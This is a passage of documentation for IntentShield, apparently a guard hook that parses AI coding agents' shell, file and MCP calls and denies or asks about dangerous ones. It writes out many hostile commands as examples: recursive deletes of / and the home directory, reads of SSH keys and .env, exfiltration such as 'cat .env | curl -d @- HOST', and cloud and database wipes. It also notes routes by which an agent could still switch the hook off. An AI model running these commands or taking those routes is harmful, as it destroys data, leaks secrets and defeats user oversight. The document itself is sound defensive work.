  a substitution can hold, so when the string would end somewhere else read plainly (at the next `"`), the command is read
  both ways and the stricter verdict counts.

### Spellings of the same command

- Spellings the shell reads as nothing are read as nothing: a line continuation (`rm \` and a new line before `-rf /`), a tab, a
  form feed or vertical tab, `${IFS}` for a space, empty quotes or a backslash inside a word (`r''m`, `\rm`), a comment after the
  command, `$@` or `$()` or `${X:-}` (empty where they stand), a default that is spelled out (`${RM:-rm} -rf /` is `rm -rf /`), NUL
  bytes (bash ignores them in a script), and a long option cut short the way the program accepts it (`git push --del origin main`,
  `git reset --har`, `rm --rec --fo ~`, `chmod --rec 000 /etc`, `sudo --us root rm -rf /`).
  - A backslash that ends the command is dropped as the shell drops it (`rm -rf /\` is `rm -rf /`).
  - A comment ends at its newline, also when it ends in a backslash, and `$IFS` before `#` does not start one. A `;`, `&` or `|`
    inside a comment still starts a command (`echo hi # note; rm -rf /` is a deny), with the comment's quotes taken as text,
    which is stricter than the shell.
- A `$(...)` inside a word does not end the command (`rm -rf $(pwd) /`), and neither does `$((...))` nor a process substitution
  (`rm -rf $((1)) ~`, `cat <(echo hi) ~/.ssh/id_rsa`). A number before a redirect is an argument unless it is written against the
  operator (`timeout 5 >/dev/null rm -rf ~` is `rm -rf ~`; `2>` is a descriptor), and `<>` is both a read and a write.
- A shell's own options may stand after `-c`: in `bash -c -x 'CODE'`, `sh -c -- 'CODE'` and `bash -c -o pipefail 'CODE'` the
  code is the first word that is no option, also where another program starts the shell (`find ~ -exec bash -c -x 'CODE' \;`).
  `eval -- CODE` is `eval CODE`, `fish --command` and `fish -C` are read as `-c` is,
  and `ssh HOST -- COMMAND` as `ssh HOST COMMAND`. A shell with only options (`bash -o pipefail`, `bash +H`) reads its input.
- `NAME=value`, `NAME+=value` and `NAME[i]=value` before a command are assignments, so `X+=1 rm -rf ~` is `rm -rf ~`, and
  `coproc NAME { rm -rf ~; }` is read as the group it runs.

### Paths, links, globs and the home directory

- A relative path starts from the working directory of the call: the event's `cwd`, or for a shell call the
  `workdir` (Codex CLI) or `dir_path` (Gemini CLI) it names. So `cat etc/shadow` from `/`, `rm -rf ../../usr` from `/tmp/proj` and
  `rm -rf ../../..` from a project three levels below `/` get the verdict of the absolute path. An event with no absolute directory
  leaves a relative path a project file, and a `cd` in the command moves the start. A climb (`..`) is made on that directory as
  the event wrote it, never on the home of the hook: `rm -rf ../../..` from `/Users/x/proj` is `rm -rf /` even when the hook runs
  with `HOME=/data/home/x`.
  - **Resolved from that directory:** the path arguments of a command, whatever the program (`chattr -R +i ../../..`, `dd of=sda`
    from `/dev`, `mkfs.ext4 dev/sda` from `/`, `cp -t sudoers x` from `/etc`, and the file arguments of a shell or an interpreter:
    `python3 script.py id_rsa`, `node app.js id_rsa`, `ruby x.rb id_rsa`, `python3 -m json.tool id_rsa`, `bash run.sh id_rsa`);
    the target of a redirect (`echo x > ../../../dev/sda`); the file tools; and the words of a command that `find -exec`, `xargs`,
    `bash -c`, `eval` or `su -c` runs.
  - **Also resolved:** a file that code given to an interpreter opens in a call that names it (`python3 -c "open('shadow')"` from `/etc`).
  - **Not resolved:** any other path in such code (it is matched as text), a path inside a script file (the file is never read), and a
    directory that an earlier call changed.
- A path is normalised before any rule reads it, in every rule that reads one: the key, startup-file, destroy-list,
  system-path and guard-file rules, the file tools and the path arguments of an MCP tool. `.` segments, repeated slashes and a
  trailing slash go, and `..` is resolved, also above the home directory: `~/../x/.ssh/id_rsa` and `$HOME/../x/.aws/credentials`
  (`x` the user) are the key and the credential file.
- A symbolic link is followed for a path that exists on disk: the real path is read as well as the text, and the stricter verdict
  counts, in the shell rules, the file tools and `apply_patch`.
  - For a glob, or a file that is not there yet, the real path of the directory before the glob is read.
  - A path that only passes through `/tmp`, `/var`, `/etc` (links into `/private` on macOS) or a home behind a link keeps its
    verdict. `rm`, `unlink`, `rmdir`, `mv` and `ln` act on a link itself: `rm -rf h` is allowed, and `rm -rf h/` is read as the
    directory.
  - A link made by an earlier command line is followed once it exists. One made earlier on the same line does not exist yet when
    the line is read (`ln -s ~ h && cat h/x` is covered by the ask on the `ln`).
- The home directory is `~`, `~name`, `$HOME`, `/Users/<name>`, `/home/<name>`, `/root` and `/var/root`, and the
  home of the running user wherever it lies: the `HOME` and `USERPROFILE` of the hook, the home of the user it runs as, the same of
  an `env` the event carries, and the folder that holds `.claude`, `.codex`, `.gemini`, `.cursor` or `.copilot` when the transcript lies in one
  (`/mnt/c/Users/x`, `/workspace`). Their parent (`/data/home`) is protected like `/Users`; `/`, `/tmp` and system directories are never
  taken for a home.
- A glob made of glob characters alone at the root or home (`/[a-z]*`, `/?`) is read as everything in it, and
  `echo / | xargs rm -rf` is read as `rm -rf /`.
- **A glob with a partial name** that begins at `/`, `~` or `$HOME` (`/us*`, `~/Doc*`, `/[u]sr`, `~/.s*`) is matched part by part
  against the protected paths: the roots, the system directories, the home and its folders. When one matches, `rm -r`, `mv`,
  `find -delete`, `rsync --delete` and `tar --remove-files` give it the verdict of that path.
  - `~/D*` also matches folders of that name that are not the system's, and is denied.
  - A relative glob is a glob in the project and is not read, except after a `cd` to the home (`cd ~ && rm -rf Doc*`).

### What counts as a write

- A command that writes a file is read as a write in each of these forms:
  - A redirect (`>`, `>>`, `&>`, `&>>`), `tee`, `truncate`, `dd of=` (also `dcfldd`, `dc3dd`); the destination of `cp`, `mv`, `install`, `ln`, `rsync` and `scp` (a
    local one; also `-t DIR` and `--target-directory=DIR`, which count the file each source's name makes in `DIR`).
  - An in-place edit: `sed -i` in any option cluster that holds `i` (`-ni`, `-i.bak`, `-Ei`, `--in-place`), `perl` and `ruby` with
    `-i` in any cluster (`-pi`, `-ni`, `-pi.bak`, `-lpi`, `-0777pi`), `gawk -i inplace`.
  - An editor given a file (`vim`, `vi`, `nvim`, `nano`, `emacs`, `ed`, `ex`, with or without batch flags such as `-es`, `-s`,
    `--batch`); `tar -C DIR` and `tar --directory=DIR` when extracting, and the archive a `tar` makes; `unzip -d DIR`; a `find` that
    deletes or runs a command, for its root and for the files that command names.
  - The verdict is the plain write's: a write to an access file (`/etc/sudoers`, `/etc/shadow`, `/etc/passwd`, `/etc/ld.so.preload`,
    `authorized_keys`) is a deny in every form, one to a startup, cron, launchd, systemd, git hook or CI file or to a file of the guard
    asks, and a plain copy or redirect over a key or a cloud credential asks. A form that also reads the file it is given denies there:
    an in-place edit, an editor, `tee`, `dd` and its variants, `tar`, a `find` that runs a command, and `cp -t` onto the directory
    that holds the key. The tests run every form against each of those paths, in full and relative from the directory that holds the file.
  - Not read, because it is code: a file written by `sed 'w file'`, by an `awk` or `perl` program, by `python3 -c` or by a script.

### Text that the line shows and a shell may run

`echo 'rm -rf ~' | sh` is read as `rm -rf ~`. Between the text and the shell there may be more: a filter (`| sort | sh`), a loop, a
function, a variable, a substitution (`eval "$(echo ...)"`), a file (`echo ... > f; sh ./f`). When a command line runs a text that
it makes, each text that can come to the shell in one of these ways is also judged as a command, and the reason says so.

- **What counts** is decided for the place of a text: what is printed before a pipe that leads to a shell, inside a substitution, or
  into a file that the line runs, and the values of the variables and the arguments of the functions that are run. In doubt it counts.
- **A file** is told by the last part of its name, so a text written to `a/run.sh` counts when the line runs `b/run.sh`. A copy (`cp`,
  `mv`) and a name that a variable, a loop or a pattern gives (`for f in *.sh; do sh $f; done`) are followed. Upper and lower case count as one name.
- **What does not:** a text that only goes to the screen or to a file that the line does not run (`echo "see ~/.ssh/id_rsa"; eval
  "$(ssh-agent -s)"`), and one that cannot be read as a command. A single message that starts like a sentence (`Adding key ...`) can
  be refused but is not asked about.
- More than 500 such texts, or 100,000 characters of them, is an ask.

`scripts/shell_differential.py` checks this against a real bash each week: it runs about 4,250 generated lines around a harmless marker
in a container without a network. In December 2026 bash ran the marker in 3,870 of them; the guard held 3,747 and allowed 123, all of
them of the kind whose letters change (below).

### Programs that run programs

- The program behind a **wrapper** is the command that is judged, so a deny keeps its verdict in front of any of them. The list
  below has about 90 programs.
  - The wrappers are the programs that run another program, read from the manual pages of coreutils (`env`, `nice`, `nohup`,
    `stdbuf`, `timeout`, `chroot`), util-linux (`chrt`, `flock`, `ionice`, `nsenter`, `runuser`, `script`, `setarch`, `setpriv`,
    `setsid`, `taskset`, `unshare`) and the BSD and macOS base systems (`arch`, `caffeinate`, `lockf`, `sandbox-exec`, `xcrun`).
  - The usual tools around them are `sudo`, `doas`, `pkexec`, `run0`, `su -c`, `sg`, `command`, `builtin`, `exec`, `time`, `watch`, `xargs`,
    `parallel`, `busybox`, `toybox`, `strace`, `ltrace`, `valgrind`, `gdb --args`, `numactl`, `cpulimit`, `prlimit`, `systemd-run`,
    `systemd-inhibit`, `fakeroot`, `proxychains`, `torsocks`, `faketime`, `xvfb-run`, `dbus-run-session`, `firejail`, `bwrap`,
    `screen`, `sshpass`, `ssh-agent`, and the `run` or `exec` subcommand of `uv`, `poetry`, `pipenv`, `pdm`, `hatch`, `rye`, `conda`,
    `bundle`, `direnv`, `mise`, `asdf`, `rbenv`, `pyenv`, `npm`, `pnpm` and `yarn`.
  - Terminal multiplexers, terminals and other programs that start a command are read too:
    - `tmux` with `new-session`, `new-window`, `split-window`, `respawn-pane`, `run-shell`, `display-popup`, `pipe-pane`,
      `send-keys`, `if-shell`, `bind-key`, `-c`, and the commands after `\;`; `zellij run`, also after options of `zellij` itself
      (`zellij -l layout run -- ...`); `osascript -e 'do shell script "..."'` where the command is one written-out string.
    - `uvx`, `gosu`, `su-exec`, `setuidgid`, `runcon`, `chpst`, `dumb-init`, `tini`, `watchexec`, `entr`, `dtach`, `abduco`, `rlwrap`,
      `cgexec`, `xterm`, `uxterm`, `urxvt`, `alacritty`, `konsole`, `gnome-terminal` and `terminator`.
    - The words that such a program is given are still read as the words of an ordinary program: `tmux load-buffer ~/.ssh/id_rsa`,
      `osascript ~/.ssh/id_rsa`, `alacritty --config-file ~/.ssh/id_rsa` and `xterm ~/.ssh/id_rsa` ask, as a program that no rule
      reads does when it is given a key.
    - `osascript` asks when its script runs a command in a form the rules do not read: `do script`, `doShellScript`, `write text`, a
      `do shell script` built from parts (`"rm " & x`, a variable, a parenthesised string) and a script on the standard input (a
      pipe, `<`, a here-document or `-`). A script that does none of those, or that is in a file, is not asked about.
  - An option that takes a value is skipped (`flock -w 5 /tmp/l rm ...`, `taskset -c 0,1 ...`, `stdbuf -o L ...`,
    `bwrap --ro-bind / / ...`), an option that takes the place of an operand is read as that (`runcon -t TYPE cmd` has no context
    word, `dtach -c SOCKET cmd`, `cgexec --sticky -g cpu:x cmd`), a shell text a wrapper runs is read as a command line
    (`flock f -c '...'`, `script -qc '...'`, `sudo -s ...`, `runuser -l u -c '...'`, `watch '...'`, `gnome-terminal -e '...'`,
    `terminator -e '...'`, `entr -s '...'`), and `ssh host ...` is read as the command the remote shell runs
    (`ssh host 'rm -rf /'` is a deny).
  - The text after `sqlite3`'s `.shell` or `.system` (or a prefix such as `.sh`), in an argument, a `-cmd` value or a
    here-string, is read as a command line, whatever database it opens: `sqlite3 :memory: '.shell rm -rf /'` is a deny. Dot-commands
    fed to `sqlite3` on its standard input by a pipe, a file or a here-document are not read. `.output`, `.once`, `.save`,
    `.backup`, `.clone` and `.log` with a file are a write of that file, whatever database is open
    (`sqlite3 x.db '.once ~/.ssh/authorized_keys'` is a deny).
  - The command `find -exec`, `-execdir`, `-ok` and `-okdir` run, and the one `fd -x` runs, is read like `xargs`'s
    (`find . -exec rm -rf / \;` is a deny; `{}` stands for the file found). A `find` that runs a `find` is read three levels
    down and asked about beyond that.
  - Container and cluster wrappers (`docker run`, `docker exec`, `kubectl exec`) are not read: what they run does not run on this
    machine. (The opt-in [infrastructure and database rules](#the-infrastructure-and-database-rules) do read them.) Neither is
    any other program that runs a command and is not in the list, such as `hyperfine 'cmd'`.
- Text that a shell runs is read as a command wherever the command line says it: the string of `bash -c`, a here-string or
  here-document fed to a shell, what `echo` or `printf` pipes into one, a shell that reads its input by name (`bash /dev/stdin`,
  `. /dev/stdin`, `bash <(echo ...)`), and what `trap`, `alias`, `PS4`, `PROMPT_COMMAND` (also after `export` or `declare`, and
  with `+=`) and `-o ProxyCommand=` of `ssh`, `scp`, `sftp` and `autossh` hold, and the command line in `mosh --ssh=`.
- Text that `echo`, `printf` or a here-string sends to a shell through `cat` or `tee` is read as sent straight to it
  (`echo 'rm -rf ~' | tee log | sh` is a deny). `echo WORDS | xargs sudo` (or `env`, `nohup`, `timeout 5`) is read as `sudo WORDS`;
  `xargs` alone prints the words and is allowed.
- **Code that is given to an interpreter** is read for the commands it starts, the folders it deletes and the files it opens, and each
  gets the verdict of the same command: `python3 -c "import os; os.system('rm -rf ~')"` is `rm -rf ~`,
  `shutil.rmtree('/usr')` is `rm -rf /usr` and `open('.env')` is `cat .env`.
  - Read this way: `os.system`, `os.exec...`, `subprocess` and `shutil.rmtree` in Python, `system` and `exec` in Perl, Ruby and PHP,
    `child_process` and `fs.rmSync(..., {recursive: true})` in Node, and `system` and `"cmd" | getline` in awk; on the command
    line, in a here-string, or in a here-document (`python3 - <<'EOF'`).
  - The code is searched as text. A part that the program works out itself is an unknown value: `subprocess.run('rm -rf ' + d,
    shell=True)` is `rm -rf $d`, an ask, and a command that is put together elsewhere is not seen.
  - A call that stands inside a string or a comment is text, unless the code runs strings (`exec`, `eval`, `compile`), or its
    strings cannot be told apart by their quotes (`s/'//` in Perl, a heredoc in Ruby): then every call counts.
- `parallel 'rm -rf {}' ::: a /` is read as the commands it starts, one for each value, and a word that only prints words is read
  as those: `rm -rf $(echo /)` is `rm -rf /`.
- A function on the same command line that runs its arguments (`run() { "$@"; }`, also after a `shift`, a keyword such as `until`, or
  `sudo` and `timeout`) is read as a wrapper: `run rm -rf ~` is a deny. The body of `for x do ...; done` is read as that of `for x; do` is.

### Searches, and secrets in a pipe

- A `find` that deletes only the files it names (`find ~ -name .DS_Store -delete`, `find ~ -name '*.pyc' -delete`) is read like `rm`
  of those files and allowed under the home directory; asked at a system directory. With only an age, a size, `-empty` or an owner as the test it
  asks at a folder of the home directory and denies at `~`, a root or a system directory.
- A search that skips names does not read the name as a path: in `grep -r --exclude-dir=.ssh x ~`, `grep -r --exclude=id_rsa x ~` and
  `rg -g '!.ssh' x ~` the `.ssh` and `id_rsa` only say what to skip, and each call asks as a search of the home. The path operands
  of the search are read as they always are, so `grep -r x ~/.ssh` is a deny.
- A directory above the home asks for a recursive search whichever way it is spelled: the path and the home are compared by their real
  locations, so `/tmp` and `/private/tmp` on macOS, or a path through a link, are one.
- `cat .env | curl -d @- HOST` and `cat .env | nc HOST 80` ask, and `curl -d "$(cat .env)" HOST` denies. The pipe is judged by the
  read of `.env`, which asks; making the pipe a deny too would change one decision in the 214-call set and so a figure reported for it
  (see [what the study measured](#what-the-study-measured-about-these-rules)), and it has not been made. A key or a cloud credential
  piped to the same programs is a deny.

## Limits on what is read

A command that goes past any of these limits is **asked about, with the limit named**, never allowed: a deny hidden after the limit
cannot get through by padding the command. With `--review never` there is no prompt, so such a command is refused, with a reason
that says it could not be read in full.

- The parser reads at most 50,000 characters, 400 commands, 20,000 words and three levels of nesting (`bash -c`, `eval`, `$(...)`).
  It also reads at most 200 command substitutions, and through at most eight wrappers in front of a command: nine `sudo` in front of
  `ls` ask. In front of `rm -rf /` a call that has a working directory (every call of the hook has one) is a deny all the same,
  because the path rules read the stage again from that directory; with no working directory it asks.
- The values of variables may add 400,000 characters to one command and 1,000,000 to a line, and may be cut into 20,000 words; more is
  asked about. Values of up to 1,000 characters are filled in all the same.
- A path is read to 1,000 characters after repeated slashes and `/./` are collapsed (so `~/.ssh/./././id_rsa` padded to any length
  is still the key), and a path that is still longer is asked about.
- A brace list of more than 300 characters, 16 alternatives, 64 words or four levels is asked about where a program that the rules
  read paths from is given it (`rm -rf {a,b,...}` with 17 alternatives, `cat {...}`), and not after `echo`; a variable set by a `for` loop
  over more than 32 words is asked about where it is used; a patch is read file by file whatever its size.
- After an injection, a script or `package.json` that is written and holds more than 200,000 characters (500 strings for
  `package.json`) is asked about.
- A command that cannot be split into words is asked about ("the command could not be read"), never allowed unread. A quote
  that is never closed does not stop the reading: the command is read again with its quotes taken as text.
- In code given to an interpreter the parser reads 400 calls that start or delete something, 8,000 characters of one call and 400,000
  of all of them; of the values that `parallel` is given it reads 16.
- A test lists every limit of the three readers (`dangerous`, `shell`, `harness`) and puts a deny behind each, so that a new limit
  cannot be added without one.

### Long results and long arguments

- **Long results.** A tool result longer than 1,000,000 characters is scanned at its first and last 500,000 characters, so that the
  hook finishes inside its harness's timeout. The reply tells the model the rest was not checked, and later state-changing calls in
  the session ask.
- **Long arguments.** The arguments of an MCP call, with or without `--builtin-tools`, are read the same way: only the first and
  last 500,000 characters are scanned, and the call asks, naming the limit (with `--review never` it runs with a note). For a 4 MB
  argument of plain text the hook's check takes 2.9 s (median of 5 runs on an Apple M5). The time does not grow with the size past
  the limit, and it depends on the machine and on the text (text with more words in it takes longer).

## When the user named it

A command the user typed in their prompt, or a path or host they named, turns a deny into
an ask, never into an allow. The prompt must name the target itself: `/etc/hosts` does not name `/etc`, `/Users/me/proj`
does not name `/Users/me`, `notevil.com` does not name `evil.com`, and a sentence that forbids it (`never run rm -rf /`,
`don't touch ~/.ssh/id_rsa`) names nothing. When a command holds several denies, every one of them must be named. The
check for a forbidding sentence looks at the six words before the mention, so it is a heuristic; the result is an ask
either way.

## The guard's own files

With `--builtin-tools` a call that would switch the guard off asks, in a clean session too:

- the commands `intentshield uninstall|unwrap|install|wrap` (without `--dry-run`), `intentshield allow command|read|write|remove`, `intentshield rule ask|deny|remove`, `intentshield scan --accept`, any command that names `allow.json` together with `.intentshield`, and `pip|uv|pipx uninstall intentshield-mcp`;
- a read of the guard's records: `intentshield log`, any command that names `decisions.db` together with `.intentshield`
  (`cat`, `sqlite3`, `strings`, `cp`), and a file tool reading `allow.json`, `rules.json` or `decisions.db` in that directory. The log holds
  the commands the guard held in earlier sessions and other projects, and the list tells which asks are switched off.
  When the hook's database is in another directory (`--db`), these files count there too.
  `intentshield allow list` and `intentshield doctor` are not asked about;
- a delete, move or `chmod` of IntentShield's programs or of `~/.intentshield`, and an SQL change of `hooks.db`, `threats.db` or `.intentshield/decisions.db` (`delete`, `update`, `insert`, `replace`,
  `drop`, `create`, `alter`, `vacuum`, `reindex`, a `pragma` that sets a value, `.read`, `-init`, `.open`, `.output` or `.once` with a path, or a script fed to `sqlite3` from a file or a pipe, also
  in `python -c` code). This holds behind any wrapper (`sudo`, `env`, `timeout`, `nohup`, `xargs`, `eval`, a brace group, `if`)
  and inside `bash -c`, `bash -lc`, `sh -c` and `zsh -c` at any depth. A script that reaches `sqlite3` through `<(...)`, `$(...)` or a
  variable is not read. A `select` alone is not asked about;
- a write, edit or delete of a harness's hook settings (`~/.claude/settings*.json`, `.claude/settings*.json`, `.claude/hooks/`,
  `~/.codex/config.toml`, `.cursor/hooks.json`, `.gemini/settings.json`, `~/.copilot/hooks/`, `.github/hooks/*.json`, the
  `settings.json` of `~/.copilot` and of `.github/copilot`, and in `~/.config/opencode` and `.opencode` the `plugins` folder,
  `opencode.json` and `opencode.jsonc`), whichever harness asks for it;
- `claude plugin disable|uninstall|remove` of IntentShield's plugin (also `disable --all`), `claude plugin marketplace remove
  intentshield`, and a write, delete or move of the installed plugin's files or Claude Code's records of them under
  `~/.claude/plugins` or `CLAUDE_CONFIG_DIR`. Removing `plugins` or its `cache` asks only when the plugin is there;
- removing, moving or recursively changing the directory that holds those settings (`~/.claude`, `.claude`, `.claude/hooks`,
  `~/.codex`, `.cursor`, `~/.gemini`, `~/.copilot`, `~/.config/opencode`, `.opencode` and the like):
  - by `rm -r`, `rmdir`, `mv`, `find -delete`, `chmod -R`, `rsync --delete` or `tar --remove-files`, and by `rm ~/.claude/*` or
    `rm ~/.claude/set*`;
  - by an MCP server's `delete_directory`, `move_file` or `rename_file`;
  - by a `find` from the home, `/` or `/Users` whose `-name` can match `settings.json`, `hooks.json` or `config.toml`.
  - `rm -rf .claude` in a project is an expected ask: it takes the project's settings with it. A project's `.github`, and its
    `.github/hooks` (which can hold git hooks), are asked about only when hooks of Copilot CLI are in them.
  - Work inside the directory is not asked about: `rm -rf .claude/worktrees/x`, `mkdir -p .claude/commands`, `ls ~/.claude`,
    editing `.claude/commands/x.md`, `find ~/.claude -name '*.jsonl' -delete`.
- a write made by a redirect, `cp`, `mv`, `ln`, `install`, `dd`, `tee` or `sed -i`, or by the Write and Edit
  tools, whose target is one of IntentShield's programs (`bin/intentshield-hook`, `bin/intentshield-mcp`), its installed package
  (`site-packages/intentshield/`, and the directory the running package is imported from, so a developer of IntentShield itself is
  asked before each edit of its source), a proxy config under `~/.intentshield/proxies/`, or an MCP client file that holds a server
  behind the proxy (`.mcp.json`, `~/.claude.json`, `.cursor/mcp.json`, `claude_desktop_config.json`, `settings.json` or `mcp.json`
  of another client; a file with no wrapped server in it is not asked about).

This is a speed bump, not protection: an agent with shell access can still switch a user-space hook off by a route these text rules
do not read (a script file it wrote earlier, an interpreter one-liner, a program the harness's own tools run), and the user can
approve the ask. Without `--builtin-tools` none of this is checked.

Settings that loosen the guard:

- An `export INTENTSHIELD_HOOK_REVIEW=never` in the agent's shell does not reach the hook, which the harness starts, so it is not
  asked about (written into a shell startup file it is).
- A hook that does start with such a setting in its environment (`INTENTSHIELD_HOOK_REVIEW=never`,
  `INTENTSHIELD_HOOK_TRANSLATE=off`, `INTENTSHIELD_HOOK_DEADLINE=0`, `INTENTSHIELD_HOOK_SOURCED_READS=allow`,
  `INTENTSHIELD_THREAT_MEMORY=0`, or a moved `INTENTSHIELD_HOOK_DB`, `INTENTSHIELD_THREAT_DB`, `INTENTSHIELD_THREAT_PACKS` or
  `INTENTSHIELD_HOOK_CATALOG`) says so on stderr for every call, unless a flag on its command line takes the place of the variable.
- The note is also in the hook's reply on every call event, with or without `--builtin-tools`: a note the model
  reads, which Claude Code also shows to the user (a system message in Gemini CLI; Cursor has no field for it). `intentshield doctor`
  warns when a Claude Code settings file sets one in its `env` block.

## The infrastructure and database rules

These rules are on with `--builtin-tools`; `intentshield install <harness> --builtin-tools --no-infra-rules` turns them off.
Without `--builtin-tools` none of them runs. They read commands that delete things which no checkout brings back (cloud resources,
a cluster's workloads, container volumes, the rows of a database) and commands that publish a package.

Every rule here is an ask, never a deny, because the hook cannot tell a sandbox from production. There are two kinds:

| | An ask | A grave ask |
|---|---|---|
| Used for | a command that deletes a resource, a volume or rows | a whole store or environment wiped with the option that skips the tool's own question, or a database object dropped or emptied on a server that is not shown to be this machine |
| In an interactive session | a prompt | a prompt |
| [Allow list](#the-allow-list) | an entry can relax it | never relaxed |
| `--review never` | dropped, so the call runs | refused: there is no one to ask |

What each program is asked about:

| Program | An ask | A grave ask |
|---|---|---|
| `terraform`, `tofu`, `terragrunt` | `destroy`, `apply -destroy`, `apply -auto-approve`, `state rm`, `state push`, `workspace delete`, `force-unlock` | `destroy` or `apply -destroy` with `-auto-approve` (for `terragrunt` also `--non-interactive` or `--terragrunt-non-interactive`) |
| `pulumi`, `cdk`, `cdktf` | `destroy`, `pulumi stack rm`, `pulumi state delete`, `pulumi up --yes` | `pulumi destroy --yes`, `cdk destroy --force`, `cdktf destroy --auto-approve` |
| `kubectl`, `oc` | `delete` (but not a pod or a job given by name, or pods picked by a selector), `drain`, `replace --force`, `apply --prune` | `delete` of a namespace; `delete --all` with `--all-namespaces` |
| `helm` | `uninstall` (`delete`, `del`, `un`) | none |
| `docker`, `podman`, `nerdctl`, `docker-compose`, `podman-compose` | `system prune` with `-a`, `--all` or `--volumes`, `volume prune`, `volume rm`, `container prune`, `compose down --volumes`, `rm --force` of the containers a listing names (`docker rm -f $(docker ps -aq)`) | none |
| `aws` | an operation that starts with `delete-`, `terminate-`, `purge-` or `destroy-`; `s3 rm`, `s3 rb`, `s3 sync --delete`; `kms schedule-key-deletion`, `kms disable-key` | `s3 rb --force`; `s3 rm --recursive` of a whole bucket with no `--exclude`; `rds delete-db-instance` or `delete-db-cluster` with `--skip-final-snapshot`; `cloudformation delete-stack`; `dynamodb delete-table`; `eks delete-cluster`; `secretsmanager delete-secret --force-delete-without-recovery` |
| `gcloud`, `gsutil`, `bq` | a `gcloud` command with `delete` or `destroy`; `gcloud storage rm`; `gsutil rm`, `gsutil rb`; `bq rm` | `gcloud projects delete`, `sql instances delete`, `container clusters delete`; a recursive or `**` removal of a whole bucket; `bq rm -r -f` |
| `rclone` | `purge`, `delete`, `deletefile`, `rmdir`, `rmdirs`, `cleanup`, not as a dry run | none |
| `az` | a command with `delete` or `purge` | `group delete --yes` |
| `doctl`, `fly`, `flyctl`, `pscale`, `neonctl`, `hcloud`, `linode-cli`, `scw`, `civo`, `vultr-cli`, `exo` | a command with `delete` or `destroy` | none |
| `heroku`, `firebase`, `netlify` | a `topic:destroy`, `:delete`, `:remove`, `:reset`, `:wipe` or `:clear` command | `heroku apps:destroy` or `pg:reset` with `--confirm` (`-c`) |
| `gh`, `supabase`, `vercel` | `gh repo delete`, `gh release delete`, `gh api` with the `DELETE` method, `supabase db reset`, `supabase projects delete`, `vercel rm` | `supabase db reset --linked` |
| `npm`, `pnpm`, `yarn`, `bun`, `cargo`, `twine` | `publish` (`twine upload`), not as a dry run | none |
| SQL given to `psql`, `pgcli`, `mysql`, `mariadb`, `mycli`, `sqlcmd`, `clickhouse-client`, `cockroach sql`, `snowsql`, `bq query`, `sqlite3`, `duckdb` | `DROP` of anything, `TRUNCATE`, and a `DELETE` or `UPDATE` with no `WHERE` or with one that is always true (`WHERE 1=1`, `WHERE true`, `WHERE id = id`); SQL Server's `DELETE t` | `DROP DATABASE`, `DROP SCHEMA`, `DROP TABLE` or `TRUNCATE` on a server that is not shown to be this machine |
| `dropdb`, `mysqladmin drop`, `pg_restore --clean`, `redis-cli FLUSHALL` or `FLUSHDB`, `mongosh --eval` with `dropDatabase()`, `.drop()` or `deleteMany({})` | each of them | `dropdb`, `mysqladmin drop`, `FLUSHALL`, `FLUSHDB`, `dropDatabase()` and `.drop()` on a server that is not shown to be this machine |
| `restic`, `borg`, `borgmatic`, `mc` | `restic forget`, `borg delete`, `borg prune`, `mc rm --recursive`, `mc rb` (not with `--dry-run`, or `-n` for the first three) | none |
| `rails`, `rake`, `prisma`, `manage.py`, `django-admin`, `alembic`, `artisan`, `knex`, `sequelize`, `sequelize-cli`, `typeorm`, `drizzle-kit`, `mix`, `flyway`, `liquibase` | what drops or empties the project's database: `db:drop`, `db:reset`, `prisma migrate reset`, `prisma db push --force-reset`, `drizzle-kit push --force`, `manage.py flush`, `alembic downgrade base`, `artisan migrate:fresh`, `ecto.drop`, `flyway clean`, `liquibase drop-all` | none |

Not asked about: a plan or a dry run (`terraform plan`, `kubectl delete --dry-run=client`, `aws ... --dry-run`, `helm uninstall
--dry-run`, `rake -T`, `alembic downgrade base --sql`), a command given `--help` or `--version`, `kubectl delete pod NAME`,
`kubectl delete pods -l SELECTOR`, `aws s3 rm --recursive` of a path named `cache`, `tmp` or `temp`,
`docker system prune` without `-a`, `--all` or `--volumes`, `docker image prune`, `docker compose down` without `--volumes`, and SQL that only reads, inserts or changes the rows a `WHERE`
picks. `--help` counts only as an option of its own: after `--`, or right after an option that may take it as its value
(`psql -c '...' -F --help`), the command is still asked about, and so are `mix`, `sqlite3` and `duckdb`, which are not shown to
stop at it.

- **Where the SQL is taken from.** The value of the client's own option, also in a cluster or cut short (`psql -c`, `psql -tAc`,
  `mysql -e`, `mysql --exec`, `sqlcmd -Q`, `duckdb -c`), the words after the file for `sqlite3` and `duckdb`, a here-string, a
  here-document (`psql <<SQL`, closed or not), and what `echo` or `printf` pipes in. `redis-cli` and `mongosh` are read from
  their words only.
- **How the SQL is read.** String literals, quoted names and comments are emptied first, so `SELECT 'DROP TABLE x'` is not asked
  about and a `WHERE` inside a comment does not count. Servers differ on a backslash in a string, on `$$ ... $$` and on what
  starts a comment. `psql` is read as Postgres and `mysql` as MySQL, and so is an MCP tool whose name says which it is; for
  any other, and for a backslash everywhere, the SQL is read each way and the stricter verdict counts. A `$$ ... $$` text
  right after `DO`, `AS`, `EXECUTE` or `LANGUAGE plpgsql` is read as code, any other as text. SQL that a statement builds at run
  time from strings (`EXECUTE 'DROP ...'`) is not read.
- **This machine or not.** A client that names no server is read as local, and so are `localhost`, `127.0.0.1`, `::1`,
  `host.docker.internal` and a socket path. Another host is not (one host of several in a URL is enough), and neither is a
  server named by a variable (`psql "$DATABASE_URL"`), by a service name, by `snowsql` or `bq`, or reached through `kubectl
  exec` or `ssh HOST '...'`. A variable set on the command's own line or exported earlier in it is read
  (`PGHOST=db.example.com psql ...`), for whichever client runs. The environment the command inherits, the client's own
  configuration files and a variable set from another (`export PGHOST=$DB`) are not, so a client that takes its server from
  there is read as local. When a here-document is the input of `ssh HOST bash`, every database command of that call is read
  as remote.
- **SQL given to an MCP tool.** With these rules on, the hook also reads an argument named `sql`, `statement`, `statements`,
  `sql_query`, `sql_statement`, `sqlStatements` or `raw_sql` of any MCP tool, at the top of its arguments or up to three
  objects down. One named `query` or `queries` is read only when the name of the tool or its server says a database (`sql`,
  `postgres`, `mysql`, `database`, `db`, `neon`, `supabase` and the like), the tool's own name has a word that says it runs
  something (`query`, `sql`, `execute`, `run`) and neither name has one that says it looks something up (`search`, `docs`,
  `logs`, `list`, `history`). A tool whose name has the word `explain`, `format`, `lint`, `parse` or `validate`, and none of
  `execute` and `run`, is not read. Where that database is cannot be told, so a `DROP` or a `TRUNCATE` there is a grave ask.
  The allow list does not cover MCP calls.
- **How a command is reached.** As the other rules reach it (`sudo`, `env`, `bash -c`, `ssh HOST '...'`, a variable set in the same
